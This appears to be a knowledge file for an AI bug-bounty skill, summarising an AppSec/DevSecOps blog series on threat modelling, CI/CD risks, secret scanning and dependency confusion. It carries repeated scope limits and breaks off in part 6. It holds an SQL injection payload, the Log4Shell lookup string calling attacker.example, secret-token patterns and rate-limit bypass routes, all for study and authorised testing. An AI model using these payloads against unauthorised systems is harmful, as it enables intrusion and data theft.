# AppSec / DevSecOps — code review, threat modelling, CI/CD

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

Bucket lens for the hunter: (a) source-code review — secure-coding pitfalls → grep-able sinks per language;
(b) threat modelling — STRIDE/DFD → the per-target threat model in `methodology/COVERAGE-MODEL.md`;
(c) CI/CD & supply-chain attack surface — exposed pipelines, secrets in repos, dependency confusion, poisoned pipeline execution.
Everything below is desk knowledge; nothing here is a finding until demonstrated on an in-scope target.

## Application Security & DevSecOps: Part 1 - Introduction & Roadmap
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-1-introduction-and-roadmap/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-1-introduction-and-roadmap.md
relevance: appsec-code-review (support/reference for the hunter)
### Topics (complete)
- Key Takeaways — AppSec = designing classes of bug out; security in every SDLC phase (SSDLC); shift left; DevSecOps = automated SAST/SCA/DAST/IAST in the pipeline.
- Where will you be by the end — pentester vs AppSec engineer/architect role contrast (point-in-time break vs prevent-by-design); role flow architect → AppSec eng → DevSecOps eng → developer → pentester, findings feed back.
- Who is this series for — prerequisites (CS background, HTTP, read code); audience list.
- What do the big terms mean — SDLC, Secure SDLC, threat modeling, shift left, CI/CD, DevOps, DevSecOps.
- Why does security shift left — cost-to-fix curve (design 1x, code ~5x, test ~10x, prod ~30x, breach 100x+; IBM SSI/NIST provenance debated); Equifax 2017 / Apache Struts CVE-2017-5638 as unpatched-dependency example.
- Roadmap — threat modeling → SDLC security → CI/CD security → DevOps principles → AppSec design principles → DevSecOps tooling → capstone.
- How security fits across the SDLC — per-phase activity: requirements (security reqs, abuse cases), design (threat model, design review), dev (secure coding, SAST, secret scanning), test (DAST/IAST/pentest), deploy (IaC + container scan, hardening), ops (monitoring, RASP, patch/response).
- Where each tool runs in the pipeline — commit (secret scan, pre-commit hooks) → build (SCA, SAST) → test (DAST/IAST, container+IaC scan) → release (signing, SBOM, policy gates) → prod (RASP, WAF, monitoring).
- What this looks like in code — minimal GitHub Actions `security.yml` running gitleaks, Trivy fs (HIGH,CRITICAL, exit-code 1), Semgrep `p/ci`.
- Culture: CALMS (Culture, Automation, Lean, Measurement, Sharing) and the Three Ways (Flow, Feedback, Continual learning).
- Tool landscape table — SAST, DAST, IAST, SCA, secret scanning, IaC scanning, container scanning, MAST, RASP with OSS examples; transcript correction (SAST/DAST/IAST/SCA + MAST + RASP).
- Frameworks — OWASP SAMM, ASVS, Top 10, WSTG, OWASP Threat Modeling + STRIDE, Microsoft SDL, NIST SSDF SP 800-218, BSIMM, SLSA, NIST SP 800-190, DSOMM.
- Capstone — open-source secure SDLC + DevSecOps pipeline.
- How to use the series / authorization-first note; FAQ (AppSec vs pentest, prerequisites, shift left, which tool, culture vs tooling); references (Shostack, Vehent, Janca, Phoenix Project).
### Techniques, checks & commands
- Tool taxonomy (OSS names worth knowing when you meet them in a target repo or CI log):
  - SAST: Semgrep, SonarQube, CodeQL, Bandit · DAST: OWASP ZAP, Nikto, Nuclei · SCA: OWASP Dependency-Check, Trivy, Grype, Syft (SBOM) · secrets: gitleaks, trufflehog · IaC: Checkov, tfsec, KICS · containers: Trivy, Grype, Dockle · mobile: MobSF.
- Reference pipeline (the "what a mature target runs" baseline):
  - `gitleaks/gitleaks-action@v2` (fails on committed key/token) · `aquasecurity/trivy-action@master` with `scan-type: fs`, `severity: HIGH,CRITICAL`, `exit-code: '1'` · `returntocorp/semgrep-action@v1` with `config: p/ci`.
- Hunter reading of a target's public repo / leaked CI config:
  - Absence of a secret-scanning step in `.github/workflows/*.yml` → raise priority of history/commit secret mining (github-leaked-secrets card); absence of SCA → raise priority of version-banner → known-CVE matching.
  - Third-party actions pinned to a mutable ref (`@master`, `@v2`) rather than a commit SHA are a supply-chain observation (see Part 10) — report only if demonstrably exploitable and in scope.
  - Semgrep `p/ci` and Trivy HIGH/CRITICAL gates catch only what their rulesets know: logic flaws, authz (IDOR/BOLA), and business logic pass through SAST/SCA — these remain the hunter's highest-yield classes even on "mature" pipelines.
- Equifax/Struts (CVE-2017-5638): reminder that a framework banner + unpatched version is a lead (unreached) until the specific vulnerable code path is reached on the target.
### Maps to
- methodology/cards/tool/code-review-tools.md · methodology/cards/recon/github-leaked-secrets.md · methodology/cards/vuln/dependency-confusion.md · methodology/COVERAGE-MODEL.md (threat model) · skills: `supply-chain-attack-recon`, `security-review`

## Application Security & SecOps: Module 1 - Introduction to Application Security Engineering
source: https://3bdo-fathi.github.io/posts/appsec-secops-module-1-introduction/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-secops-module-1-introduction.md
relevance: reference-only
### Topics (complete)
- Key Takeaways — AppSec = find, fix, prevent at Layer 7; people + process + tools; AppSec eng vs pentester; every methodology follows an SDLC; SSDLC attaches security per phase.
- Defining AppSec — Layer 7 focus (logic, APIs, data handling, not network/OS); starts before code; people/process/tools; finding vs fixing vs preventing (prevention is the valuable part).
- AppSec Engineer vs Penetration Tester — focus, engagement model (continuous vs point-in-time), collaboration, tools (SAST/DAST/SCA/IDE vs Burp/Metasploit/custom).
- Development Methodologies — Waterfall (security as final phase), Agile (lightweight checks per sprint), DevOps (integrated → DevSecOps).
- Understanding the SDLC — Planning/Design/Code/Test/Deploy with the security question per phase (abuse cases; trust boundaries; secure code; holds up against attack; configured+monitored).
- Transition to SSDLC — Design→threat modeling, Coding→IDE/SAST, Build→SCA/pipeline audits, Test→DAST, Ops→real-time monitoring.
- The three core tool families — SAST (source, white box), DAST (running app, black box), SCA (dependencies).
- The Course Ahead — modules: intro, backend architecture, threat modeling & system design, secure development & code assurance, pentest & assessment, DevSecOps pipeline integration, security monitoring, traffic control & automated threat protection.
- References (OWASP ASVS/SAMM, NIST SSDF, Microsoft SDL, OWASP DevSecOps Guideline, OSI model, Cyber3rb course).
### Techniques, checks & commands
- No concrete technique. Useful framing for the per-target threat model: per SDLC phase ask "abuse cases? where are trust boundaries? is code safe? does it hold against attack? configured+monitored?" — the Design-phase question (trust boundaries) is the one the hunter reuses when building the COVERAGE-MODEL threat model.
- Methodology tell: Agile/fast-sprint shops can't run full audits per sprint → newly shipped features (fresh JS chunks, new API routes) are the least-reviewed surface; prioritise diffed/new surface (pairs with `bb-js-drift-check`).
### Maps to
- methodology/COVERAGE-MODEL.md · skill `bb-js-drift-check`

## Application Security & DevSecOps: Part 2 - Threat Modeling with STRIDE and Threat Canvas
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-2-threat-modeling/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-2-threat-modeling.md
relevance: web-bb-support (feeds the per-target threat model)
### Topics (complete)
- Key Takeaways — design-time threat finding; 4 questions; design phase; DFD + trust boundaries; STRIDE; every threat ends in mitigate/accept/defer.
- What is threat modeling — attack-surface map (exposed parts, assets, internet-facing vs internal); in-house vs as-a-service; Shostack's four questions (what are we building / what can go wrong / what will we do / did we do a good job).
- Why bother (business case) — cost reduction, holistic view, baseline for SAST/DAST (endpoints, flows, sensitive assets), concrete tracked conversations.
- Where it sits in the SDLC — design phase, any methodology.
- Building blocks & DFD — entity/threat actor, process, data store, trust boundary; arrow direction (one-way sensor push vs two-way request/response changes threats).
- DFD notation at a glance — entity (stadium), process (rectangle), data store (cylinder), trust boundary (dashed); mark every boundary crossing first; Threat Dragon palette.
- Frameworks — STRIDE (Microsoft, per-element), PASTA (7-stage risk-centric), OCTAVE (CERT/SEI organisational), VAST (agile/scale); tools: Threat Dragon, Microsoft TMT, SecureFlag, OWASP Threat Canvas.
- STRIDE in depth — letter → property violated → typical element → web example.
- Worked example: bookstore — brief-to-DFD translation (app internet-facing, S3 in AWS boundary, customer DB internal, registered user on internet).
- Step 1 DFD with trust boundaries; Step 2 select threats by relevance (auth, authz/privesc, clickjacking on payment page, XSS, account-lockout DoS, logging, file upload, SQLi only because a DB exists); Step 2b STRIDE per element matrix; Step 2c three threats to code (upload→stored SVG XSS, SQLi, clickjacking); Step 2d attack trees (account takeover goal); Step 3 mitigation status (mitigated / in progress / open / accepted) + risk threshold; Step 4 export (Threat Canvas summary PDF, Pro: commit model to Git).
- Score & prioritise — Risk = Likelihood × Impact, risk matrix, threshold line; DREAD (Damage, Reproducibility, Exploitability, Affected users, Discoverability) as older 1–10 scoring.
- Threat libraries — OWASP Top 10, MITRE ATT&CK, MITRE CAPEC, CWE; bookstore mapping (SQLi A03/CWE-89, IDOR A01/CWE-639, stored XSS A03/CWE-79, upload CWE-434, logging A09/CWE-778).
- Threat modeling at DevOps speed — continuous lightweight model, threat-model-as-code (pytm, Threagile) reviewed in PRs and run in CI.
- Threats → security requirements — ASVS areas (V2 auth/MFA, V4 ownership checks, V5 parameterised queries, V3 Secure/HttpOnly/SameSite cookies, V7 logging w/o sensitive data); Capital One 2019 SSRF→metadata→over-permissioned creds as a boundary-crossing example.
- Good practice & pitfalls — model early/often, relevance-driven, trust boundaries first, decision per threat, collaborative.
- Hands-on practice, FAQ, references (OWASP TM cheat sheet, NIST SP 800-154, PASTA paper, Shostack).
### Techniques, checks & commands
- Building the per-target threat model (COVERAGE-MODEL §1a) the AppSec way, adapted for black-box:
  - Draw the DFD from recon: entities = anon user, each controlled role, admin, external systems (IdP, payment, webhooks); processes = each host/service/API; data stores = DBs implied by search/listing, object storage (S3/GCS hosts seen in uploads/CDN URLs), queues, caches; trust boundaries = internet ↔ edge app, app ↔ internal DB, app ↔ cloud storage, tenant ↔ tenant, role ↔ role.
  - Mark every flow that crosses a boundary first — the post's rule is that most real findings cluster on crossings. For a hunter: user→app (authz, injection), app→storage (upload, bucket ACL), app→internal fetch (SSRF — the Capital One pattern), app→third-party (webhooks, OAuth).
  - Relevance filter: only list threats the architecture can reach (SQLi only if a DB-backed query surface exists; upload threats only where files are accepted). Record exclusions with a reason — that becomes the "what was not tried and why" part of a clean negative.
- STRIDE → web bug-class routing (run per DFD element):
  - S (authentication) on entities/processes → login bypass, JWT/SAML/OAuth flaws, session fixation, password reset, 2FA bypass.
  - T (integrity) on flows/stores → parameter tampering (price/qty), mass assignment, request smuggling, cache poisoning, file overwrite, stored XSS.
  - R (non-repudiation) on processes → missing audit logs; mostly not bounty-reportable alone — note only.
  - I (confidentiality) on flows/stores → IDOR/BOLA reads, verbose errors, source maps, public buckets, token leakage over the wire (no HTTPS / weak cookie flags).
  - D (availability) on processes/stores → account lockout abuse — Floor: availability impact is out; note as theory, never fire.
  - E (authorization) on processes → vertical privesc, role confusion, admin-function access, upload → code execution.
  - Per-element matrix pattern from the post: user entity → S,R; web app process → all six; user↔app flow → T,I,D; app↔DB flow → T,I (SQLi, other customers' rows); app↔S3 flow → T,I,E (malicious upload, public bucket); DB store → T,I,D; S3 store → T,I (world-readable objects, overwrite).
- Attack-tree for account takeover (use as an ATO hypothesis checklist): steal session (stored XSS via profile image; token over plain HTTP / weak cookie flags) · reset password (reset with no rate limit or weak token; Host-header poisoning of the reset link) · guess creds (no lockout + leaked password list — credential stuffing is generally out of program scope; do not fire).
- Code-review sinks shown (vuln → fix):
  - Node upload: `req.file.originalname` used as S3 `Key` and `req.file.mimetype` used as `ContentType` → attacker controls key (path/overwrite) and serves `image/svg+xml` with script → stored XSS. Fix pattern to check for: MIME allowlist, re-encode (`sharp(...).png()`), random key `avatars/${crypto.randomUUID()}.png`, fixed `ContentType: "image/png"`, `ContentDisposition: "attachment"`.
  - Python SQLi: f-string into `cur.execute(q)` (`f"SELECT * FROM books WHERE title LIKE '%{term}%'"`) — payload shape `' UNION SELECT password,2,3 FROM users -- `; fix `cur.execute("... LIKE %s", (f"%{term}%",))`.
  - Clickjacking headers: `Content-Security-Policy "frame-ancestors 'self'"` and `X-Frame-Options "SAMEORIGIN"` — absence on a sensitive-action page (payment/checkout) is the relevant case.
- Prioritisation that mirrors hunter ranking: Likelihood (internet-facing? exploit exists? skill needed?) × Impact (data, money, safety). Maps to COVERAGE-MODEL host/surface ranking. DREAD letters are a quick sanity check, not a severity source — severity is still set by the validator per SEVERITY-RUBRIC.
- Threat-model-as-code artifacts that may appear in a target repo: `pytm` (`from pytm import TM, Server, Datastore, Actor, Boundary, Dataflow`; `tm.process()`), Threagile YAML. If a target's public repo contains one, it is a free DFD: read its boundaries and "accepted" risks — accepted risks are where the owners knowingly left gaps (still subject to program exclusions).
- Library mapping for reports: OWASP Top 10 + CWE ids (CWE-89, CWE-639, CWE-79, CWE-434, CWE-778); CAPEC for attack patterns per DFD element.
### Maps to
- methodology/COVERAGE-MODEL.md §1a · methodology/cards/vuln/file-upload.md · methodology/cards/vuln/clickjacking.md · methodology/cards/vuln/sql-injection.md · methodology/cards/vuln/account-takeover.md · methodology/cards/vuln/reset-password.md · methodology/cards/vuln/cloud-ssrf.md · skills: `ato`, `file-upload`, `clickjacking`, `sqli`

## Application Security & DevSecOps: Part 3 - Hands-On Threat Modeling with Threat Dragon
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-3-threat-dragon/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-3-threat-dragon.md
relevance: web-bb-support (threat model + code-review sinks)
### Topics (complete)
- Key Takeaways — STRIDE as six attack categories; Threat Dragon (free, JSON → Git); multi-tier with DMZ; edge carries most threats; priority from likelihood × impact.
- STRIDE from the attacker's side — S steal token/creds/brute force; T intercept-modify-forward; R deny action / logging proof; I data exposed via unauthorised access; D DoS/DDoS; E horizontal or admin escalation; defence per letter.
- Tampering, concretely — on-path rewrite of `POST /api/transfer {"to","amount"}`; defences TLS + HMAC-signed service messages (`hmac.compare_digest`) + server-side authz re-check.
- What is Threat Dragon — workflow (model → identify → mitigate → export JSON → commit); Threat Canvas vs Threat Dragon comparison (login, storage JSON, STRIDE + LINDDUN/CIA).
- Setting it up — ThreatDragon.com, GitHub or local session, sample/new model, owner/reviewers, save JSON, pick STRIDE.
- Worked example: multi-tier app — Step 1 components & flows (user/admin → web server in DMZ → app server → DB; flow properties bidirectional/encrypted/public network); Step 2 trust boundaries (Internet; DMZ/internal) + defence-in-depth chain (edge WAF/TLS/rate limit → DMZ reverse proxy → internal app → encrypted DB); Step 3 STRIDE per element (edge web server & app server all six; user↔web T,I,D; web↔app T,I,E incl. request smuggling; app↔DB T,I; DB T,I,D) and threat concentration at the edge; Step 3b lateral movement (edge → app → DB, broken by segmentation + least-privilege DB creds); Step 4 threats & mitigations per STRIDE with priorities (Threat Dragon edit dialog: type/status/severity/mitigation); Spoofing entry with nginx login rate limit; Tampering entry (TLS, cert pinning, HMAC); summary table; Step 4b remaining four in code (repudiation audit-log JSON to WORM/SIEM; info-disclosure least-privilege Postgres GRANT/REVOKE; DoS nginx api rate limit 429; EoP ownership+role check `get_order`); Step 5 export JSON shape (`summary`, `detail.diagrams[].cells`, `detail.threats[]` with title/type/status/severity/description/mitigation).
- Good practice & pitfalls — one tool, model tiers, priority per threat, keep model alive, both STRIDE views.
- Hands-on practice, FAQ (Dragon vs Canvas, edge concentration, DMZ, attacker-side STRIDE, model-as-code), references (TLS/Auth/Logging cheat sheets, NIST SP 800-41).
### Techniques, checks & commands
- Threat-model use for ranking surface: the internet-facing edge (reverse proxy/web server) and the user↔edge flow attract every STRIDE letter → rank edge/proxy behaviours (path normalisation, header handling, caching, smuggling) high in COVERAGE-MODEL host ranking; the web↔app hop is where front-end/back-end parsing disagreements live (request smuggling, 403 bypass via proxy≠backend normalisation, hop-by-hop header abuse).
- Tampering in a bug-bounty context is client-side parameter tampering, not MITM: the `{"to": "alice", "amount": 100}` → `{"to": "attacker", "amount": 10000}` rewrite is exactly the business-logic test from your own Burp/Chrome session (own accounts only; no real money movement — Floor).
- Rate-limit config patterns to test against (observable: 429 after N tries):
  - `limit_req_zone $binary_remote_addr zone=login:10m rate=5r/m;` + `location /login { limit_req zone=login burst=5 nodelay; }` — the limit is bound to an nginx `location` match and to the client IP as nginx sees it. Hypotheses: (1) alternate routes to the same handler not covered by the location (`/login/`, `/Login`, `/api/login`, `/login;x`, `/v1/auth/login`, GraphQL/mobile endpoints) are unlimited; (2) if nginx sits behind a CDN/LB, `$binary_remote_addr` may be the proxy IP (shared bucket) or, if `real_ip`/`X-Forwarded-For` is trusted, spoofable per request.
  - `limit_req zone=api burst=40 nodelay; limit_conn_status 429;` on `/api/` only — routes outside `/api/` (legacy, `/graphql`, `/internal`) may be unthrottled. Never stress-test: prove with a small count on a controlled account (Floor: no availability impact).
- HMAC integrity check sink (code review): correct = `hmac.new(secret, body, hashlib.sha256).hexdigest()` compared with `hmac.compare_digest`. Grep for signature checks using `==`/`!=`/`strcmp`/`equals` (timing leak), signature computed over parsed-then-reserialised JSON instead of raw body (canonicalisation bypass), or verification skipped when the signature header is absent.
- Authorization sink (code review / IDOR): the fixed pattern is `if order.owner_id != current_user.id and not current_user.is_admin: abort(403)` after the lookup. Grep handlers that call `find(id)`/`get(id)`/`findById` with a request-supplied id and return without an owner comparison; note the 404-vs-403 ordering (`None → 404`, foreign → 403) is itself an existence oracle for object ids.
- Least-privilege DB evidence: an app role limited by `GRANT SELECT, INSERT, UPDATE ON orders, users TO app_rw;` and `REVOKE ALL ON pg_catalog.pg_authid` caps SQLi impact — when escalating a confirmed SQLi, `current_user`/privilege checks are the honest-severity input (Floor: read one row to prove, no dumping).
- Repudiation/logging: structured audit records (`ts, event, actor_id, source_ip, detail, request_id, result`) — relevant to a hunter only as an information-disclosure check: logs/exports that echo `source_ip`/actor ids of other users, or log viewers reachable cross-tenant.
- Threat Dragon JSON (`detail.threats[]` with `"status": "Open"`) in a public repo = the owner's own list of unmitigated threats; read as leads, never as findings.
### Maps to
- methodology/COVERAGE-MODEL.md · methodology/cards/vuln/rate-limit-bypass.md · methodology/cards/vuln/http-request-smuggling.md · methodology/cards/vuln/403-and-401-bypasses.md · methodology/cards/vuln/idor.md · methodology/cards/vuln/webhook-security.md · methodology/cards/vuln/timing-attacks.md · methodology/cards/vuln/business-logic-vulnerabilities.md · methodology/cards/tech/nginx.md · skills: `rate-limit-bypass`, `idor`, `business-logic`

## Application Security & DevSecOps: Part 4 - DevSecOps, CI/CD and the Top 10 CI/CD Security Risks
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-4-devsecops-cicd/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-4-devsecops-cicd.md
relevance: web-bb-support (CI/CD & supply-chain attack surface)
### Topics (complete)
- Key Takeaways — DevOps speed shipped insecure code faster; balance speed/security/quality; shift left; gated pipeline; OWASP Top 10 CI/CD risks (CICD-SEC-1…10); CrowdStrike & SolarWinds.
- What is DevSecOps — before DevOps (devs deploy) → DevOps (ops automates build/deploy) → DevSecOps (security gates every stage).
- Speed / security / quality balance triangle.
- Why you need it — CrowdStrike 19 July 2024 (Falcon Sensor content update, ~8.5M Windows BSOD, ~$5B; lesson: staged/canary rollout); traditional security too slow → shift left; compliance (Visa/Mastercard, PCI-style SDLC expectations).
- Key principles — security by design across IaC, policy-as-code, CI/CD, containers; automation + human judgement loop; security code reviews (automated + manual); report & track findings (vuln management).
- Tool landscape — SAST (Veracode, SonarQube, Semgrep; false positives), DAST (ZAP, Burp, Veracode DAST), SCA (Snyk, Black Duck, Dependency-Check), IAST, IaC/container (Trivy, Checkov, tfsec), mobile MASVS (MobSF, MASTG); corrections (Trivy is not mobile); why layering.
- CI/CD meaning — CI = build artifacts (WAR/JAR, bundles, images); CD = deploy/deliver.
- Pipeline as a train — Plan (threat model) → Develop (secure coding, SAST, review) → Build (SCA, SBOM) → Release (signing, hash) → Deploy (hardened config, secrets mgmt) → Monitor (logging/alerting); GitHub Actions example (semgrep ci, trivy fs, syft SBOM, checkov, cosign sign-blob).
- OWASP Top 10 CI/CD Security Risks — 1 insufficient flow control; 2 inadequate IAM; 3 dependency chain abuse (dependency confusion, typosquatting, compromised upstream; SBOM + grype); 4 poisoned pipeline execution (untrusted pipeline scripts, over-trusted dynamic runners/agents); 5 insufficient PBAC (blast radius of a compromised job); 6 credential hygiene (plaintext `sk_live_` in env vs runtime-injected secret); 7 insecure system configuration (default/unhardened CI server, exposed ports); 8 ungoverned 3rd-party services/plugins; 9 improper artifact integrity (sha256sum, cosign verify-blob); 10 insufficient logging/visibility; grouping of risks onto the pipeline.
- Real-world incidents — SolarWinds Orion poisoned build (SEC-3+4+9; signed backdoor via normal update; lessons: don't auto-update blindly, signatures prove origin not pipeline trust); CrowdStrike as internal skipped-gate mirror image.
- Good practice & pitfalls; hands-on practice; FAQ; references (NIST SP 800-204D, CISA/NSA Defending CI/CD, Sigstore, CycloneDX).
### Techniques, checks & commands
- Pipeline commands (recognise in a target's repo/CI logs):
  - `semgrep ci --config auto` · `trivy fs --scanners vuln,secret --exit-code 1 .` · `syft dir:. -o cyclonedx-json > sbom.json` · `grype sbom:sbom.json --fail-on high` · `checkov -d ./infra --quiet` · `cosign sign-blob --yes build/app.jar > app.jar.sig` · `cosign verify-blob --signature app.jar.sig app.jar` · `sha256sum app.jar > app.jar.sha256` / `sha256sum -c app.jar.sha256`.
- CICD-SEC risks as externally observable hunter leads (all desk/passive unless the program explicitly scopes CI/CD and repos):
  - SEC-2 / SEC-6 (identity, credential hygiene): plaintext secrets in pipeline YAML `env:` blocks (pattern `sk_live_`, `AKIA`, `ghp_`, `glpat-`, `xoxb-`), in public CI run logs, in build artifacts, or in deleted-but-in-history commits → github-leaked-secrets workflow. Floor: prove real+reachable with the least-privileged read-only identity check the program allows, report, never use to authenticate.
  - SEC-3 (dependency chain): unclaimed internal package names leaked via `package.json`, lockfiles, source maps, `requirements.txt`, error stacks, or an exposed `sbom.json` (CycloneDX) → dependency-confusion candidate; typosquat-adjacent names. Proof is name-unclaimed + resolver config evidence; never publish a payload package unless the program explicitly authorises a benign callback-only PoC.
  - SEC-4 (poisoned pipeline execution): public-repo workflows that run untrusted PR/issue content with secrets (desk-read the YAML; see Part 10 for the exact triggers). Treat as reportable only with program authorisation for repo testing.
  - SEC-7 (insecure system config): internet-exposed CI/CD consoles on in-scope hosts — Jenkins (`/script`, `/asynchPeople/`, `/job/*/lastBuild/consoleText`), GitLab (`/explore`, public projects/snippets), ArgoCD, Drone, TeamCity, Artifactory — anonymous read of job configs/logs is the confirm rung; script consoles are RCE (stop at proof of access, no execution beyond a benign marker, and only if in scope).
  - SEC-8 (3rd-party services): third-party Actions/plugins referenced by mutable tag (`@master`, `@v1`) rather than full SHA — observation/hardening note, not usually a bounty finding alone.
  - SEC-9 (artifact integrity): app/agent update or plugin download endpoints served without signature/hash verification (HTTP downloads, unsigned manifests) — an integrity lead; demonstrate only read-side (what the client would accept), never push a modified artifact.
- SBOM as recon: an exposed CycloneDX/SPDX file (`sbom.json`, `bom.xml`, `/.well-known/sbom`) gives exact component@version → map to known CVEs → each is `unreached` until the vulnerable path is shown on the target.
- Incident lessons for severity honesty: SolarWinds shows a valid signature only proves which pipeline built it; a "signed" artifact is not evidence of integrity if the build is compromised.
### Maps to
- methodology/cards/vuln/dependency-confusion.md · methodology/cards/recon/github-leaked-secrets.md · methodology/cards/tech/git.md · methodology/cards/tech/artifactory-hacking-guide.md · methodology/cards/tech/debug-and-admin-endpoints.md · methodology/cards/tool/code-review-tools.md · skills: `supply-chain-attack-recon`, `dependency-confusion`, `tech-saas-devtools`

## Application Security & DevSecOps: Part 5 - The DevOps Pipeline, Version Control and Secret Scanning
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-5-pipeline-version-control/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-5-pipeline-version-control.md
relevance: web-bb-support (secrets in repos / exposed VCS)
### Topics (complete)
- Key Takeaways — pipeline = ordered stages, automation = self-running; team needs secured shared code storage; version control (track, branch, roll back); Git distributed vs SVN centralised; GitHub (hosted) vs GitLab (self-hosted); secrets survive in history → rotate + rewrite.
- What is a pipeline (and automation) — developer → VCS → build → test → deploy → monitor.
- Why a team needs source-code storage — repository + securing it; five questions: access control, change tracking, IDE integration, multiple versions, hosting choice.
- What version control gives — parallel feature branches; multi-member tracking/rollback; branch/merge diagram.
- Branching strategies — Git Flow (long-lived develop/release/hotfix), GitHub Flow (short branches + PR), trunk-based (daily merges + feature flags); long branches = unreviewed blind spot.
- Git vs SVN — distributed full-history clones vs central server working copies; offline, branching, history location.
- GitHub vs GitLab — SaaS vs self-hosted; GitHub Actions vs GitLab CI; control-vs-convenience trade-off.
- Security concerns of a Git repo — authentication (compromised dev account), access control (ex-employee admin), secrets in history.
- The secret-in-history trap — Git stores immutable content-addressed snapshots; delete-commit leaves old snapshot reachable; demo (`git log -p | grep`, `git show HEAD~1:config.env`); Uber 2016 (AWS keys in a private GitHub repo → S3 with 57M records).
- Finding it: Gitleaks — `gitleaks detect --source . --verbose`; finding reported against the original commit.
- Fixing it properly — rotate first, then `git filter-repo --path ... --invert-paths` / `--replace-text` (or BFG), force-push.
- Preventing it — pre-commit gitleaks hook (`rev: v8.18.0`), CI gitleaks-action with `fetch-depth: 0`.
- Keep secrets out — `.gitignore` (`.env`, `*.pem`, `*.key`, `config.env`, `secrets/`), `os.environ["DB_PASSWORD"]`, commit `.env.example`.
- Harden the repository — branch protection on main (CICD-SEC-1), CODEOWNERS, signed commits (GPG/SSH), org-wide MFA, least privilege + de-provisioning (CICD-SEC-2); mapping to CICD-SEC-1/2/6.
- Hands-on: TryHackMe "Intro to Pipeline Automation" — answers GitHub / GitLab / GittyLeaks (kootenpv/gittyleaks vs gitleaks).
- Good practice & pitfalls, hands-on practice, FAQ (deleted secret gone? rotate vs scrub; private repo safe? Git vs SVN; GitHub vs GitLab), references (GitHub removing sensitive data, Pro Git, OWASP Secrets Management).
### Techniques, checks & commands
- History mining (on a repo the program puts in scope, or the target org's own public repos):
  - `git log -p | grep -A2 DB_PASSWORD` · `git show <commit>:config.env` · `git show HEAD~1:config.env` — a secret removed by a later commit is still in the earlier snapshot.
  - `gitleaks detect --source . --verbose` over a full clone (`git clone` without `--depth`; in CI the equivalent is `fetch-depth: 0`) — findings are attributed to the introducing commit, not HEAD. Also `gittyleaks` (kootenpv) as an alternative.
  - Shallow clones / CI with default `fetch-depth: 1` only scan HEAD — if a target's secret-scan workflow lacks `fetch-depth: 0`, historical secrets were never scanned → history is the high-yield place.
  - Files to grep for first: `config.env`, `.env`, `*.pem`, `*.key`, `secrets/`, `.env.example` (shows the variable names to hunt for elsewhere, e.g. in JS bundles or error pages).
- Rewritten history is not gone everywhere: forks, existing clones, cached PR refs, mirrors and package tarballs may still carry the secret — check forks/mirrors of an org repo when a known-removed secret is suspected (passive read only).
- Floor reminders: the Uber-2016 pattern (repo key → S3 PII) is exactly the escalation the Floor forbids. Prove a found key is live with the least-invasive identity call the provider offers (e.g. a whoami-style call) only if the program permits, then stop and report; never list buckets or read data with it.
- Exposed VCS on web hosts (black-box twin of this topic): `/.git/HEAD`, `/.git/config`, `/.svn/entries`, `/.svn/wc.db` on in-scope hosts → reconstruct source/history passively → then run gitleaks over the reconstructed repo (git card covers the dump tooling).
- Repo-hardening observables (a public org repo tells you its controls): presence of `.github/CODEOWNERS` covering `/.github/workflows/` (workflow edits need appsec review), `.pre-commit-config.yaml` with gitleaks, signed-commit "Verified" badges. Missing CODEOWNERS on workflows + broad write access is a PPE pre-condition (Part 10), not a finding.
- Commands for the defender side (recognise in remediation advice): `git filter-repo --path config.env --invert-paths`, `git filter-repo --replace-text <(echo 'S3cr3t!==>REMOVED')`, BFG; `git config --global commit.gpgsign true`, `gpg.format ssh`, `user.signingkey ~/.ssh/id_ed25519.pub`. Remediation advice in reports: rotate first, purge second.
### Maps to
- methodology/cards/recon/github-leaked-secrets.md · methodology/cards/tech/git.md · methodology/cards/recon/wide-source-code-search.md · skills: `supply-chain-attack-recon`, `token-scan`, `info-and-document-disclosure`

## Application Security & DevSecOps: Part 6 - Dependency Management and Supply-Chain Risk
source: https://3bdo-fathi.github.io/posts/appsec-devsecops-part-6-dependency-management/  ·  file: knowledge/3bdo-fathi/appsec-devsecops/appsec-devsecops-part-6-dependency-management.md
relevance: web-bb-support (dependency confusion, vulnerable components)
### Topics (complete)
- Key Takeaways — ~80% of an app is dependencies; dependency managers; external vs internal risk; dependency confusion, SBOM tracking, hard patching; Log4Shell blast radius; defences (SCA, SBOM, pin/lock, update PRs, scoped private registry).
- Are you really writing your own code — every `import` (e.g. `requests`, `django.db`) is a recursive trust decision.
- What is a dependency manager — ecosystem table: npm/yarn/pnpm → npmjs.com; pip/poetry → PyPI; NuGet → nuget.org; Maven/Gradle → Maven Central; internal → JFrog Artifactory / Nexus; manifests+lockfiles as source of truth (`package.json`+`package-lock.json`, `requirements.txt`, `pom.xml`).
- Internal vs external dependencies — external: no control, supply-chain compromise of registry/CDN, public CVE research; internal: no upstream updates, no default maintainer, you own security, shared blast radius across all your apps, complacency.
- Core concerns — 1 dependency confusion (public `internal-auth-lib@99.0.0` beats private `1.2.0`); 2 tracking via SBOM; 3 patching is hard (transitive conflicts, e.g. lib-b forcing lib-c 3.0 that breaks lib-a; backports).
- Why the blast radius is so large — one component under many apps.
- Case study Log4Shell (CVE-2021-44228) — CVSS 10.0 zero-day; `${jndi:ldap://attacker.example/x}` in any logged field (username, User-Agent, chat); LDAP → malicious class → RCE; lesson: SBOM holders answered in minutes.
